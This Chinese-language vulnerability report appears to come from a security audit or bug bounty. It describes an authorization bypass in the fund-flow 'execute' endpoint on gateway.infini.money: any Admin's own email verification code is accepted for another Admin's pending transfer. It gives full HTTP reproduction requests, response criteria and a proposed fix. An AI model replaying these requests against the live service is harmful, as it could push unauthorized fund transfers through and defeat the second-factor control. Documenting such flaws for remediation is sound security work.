# 资金单据 execute 的邮箱验证码不绑定单据归属

**归类**：auth-bypass / 业务逻辑（二次确认因子未与资源绑定）
**严重度**：low（验码绕过已证实；因 KYC0 日限额=0 未实际动账）
**入口**：`POST https://gateway.infini.money/organization/user/fund-flow-entries/{entry_id}/execute`

## 1. 原理与前提

`email_verify_code` 的校验只做两件事：码值正确 + 码是发往**执行者自己**的收件邮箱。
它不校验「这个码所属的邮箱/操作者」与「`entry_id` 所属的 Admin/主体」是否一致，
也不要求执行者就是单据创建人。

因此：组织内任一 Admin 用自己的码，即可替另一 Admin 推进其待执行资金单 —— 二次确认
因子形同虚设（不需要他人收件箱，也不需要他人会话，只用他人**单据 ID**）。

前提：
- 同一 organization 下至少两个 Admin 业务会话（Cookie `access_token`）；
- 各自能读取自己注册邮箱的验证码；
- 单据处于 `ready_to_pay`（exemption 豁免下 1 USD quick-transfer 即可建单）；
- 组织 KYC 等级决定第三步是 `code=0`（真执行）还是 `code=30005`（日限额拦截）。

## 2. 完整复现

以 A 打 B 的单为例，反向同理。

### 步骤 1：B 建一张待执行单据

```http
POST /organization/quick-transfer/requests HTTP/1.1
Host: gateway.infini.money
Cookie: access_token=<ADMIN_B_TOKEN>
Content-Type: application/json

{"transfer_method":"on_chain","target_amount":"1",
 "on_chain":{"chain_id":"TRON","token_id":"TRON_USDT","wallet_address":"<ADDR>"}}
```

```json
200 {"code":0,"data":{"entry_id":"<ENTRY_B>","status":"ready_to_pay"}}
```

### 步骤 2：A 向自己的邮箱取 type=5 码

```http
POST /portal/organization/gen-email-verification-code HTTP/1.1
Host: gateway.infini.money
Cookie: access_token=<ADMIN_A_TOKEN>
Content-Type: application/json

{"email":"<ADMIN_A_EMAIL>","type":5}
```

```json
200 {"code":0}
```

→ 码投递到 A 的邮箱（**不是** B 的）。

### 步骤 3：A 用 A 的码执行 B 的单

```http
POST /organization/user/fund-flow-entries/<ENTRY_B>/execute HTTP/1.1
Host: gateway.infini.money
Cookie: access_token=<ADMIN_A_TOKEN>
Content-Type: application/json

{"email_verify_code":"<A收到的码>"}
```

```json
200 {"code":30005,"message":"amount exceed daily limit"}
```

## 3. 判据

| 回显 | 含义 |
|---|---|
| `code=0` | 验码通过且单据已执行（真实动账） |
| `code=30005` / `amount exceed daily limit` | **验码已通过**，仅被 KYC/日限额拦下 —— 缺陷成立 |
| `10004` 一类验证码错误 | 验码未通过（此时才是修复/未命中） |

要点：把 `30005` 读成「失败」是误判；它证明的是 `email_verify_code` 校验被跨主体接受了。

补充佐证：
- 阳性对照：A 用自己的码执行**自己**的单 → 同样 `30005`，证明码本身有效；
- 双向对照：B 用 B 的码执行 A 的单 → 同样 `30005`；
- 每次 PRE/POST `GET` 单据 `status` 均为 `ready_to_pay`，说明确实停在验码之后、动账之前。

## 4. 常见失败原因

1. 码被复用/过期（一次性，每次尝试重新 `gen`）；
2. 两个账号不在同一 organization（跨组织该结论不成立，需另测）；
3. 单据不是 `ready_to_pay`（先建单；`exemption` 下小额单可直接进该状态）；
4. 目标已修复：`execute` 开始校验 `entry.owner == token.subject`，跨主体会直接返回验证码/权限错误；
5. 组织日限额 > 0 时第三步会真正执行 —— 测试前必须确认授权与金额上限，避免产生真实资金副作用。

## 5. 影响面与修复建议

- 影响：同组织内任一 Admin 可代他人完成资金单据的二次确认，绕过「必须单据所有人邮箱确认」的
  控制意图（内部人越权 / 责任不可追溯）。金额上限由 KYC 决定。
- 修复：`email_verify_code` 校验时同时绑定（a）`entry_id`（b）单据所属 user/主体
  （c）码的收件邮箱与该主体一致，并在服务端记录执行者与所有人以便审计。
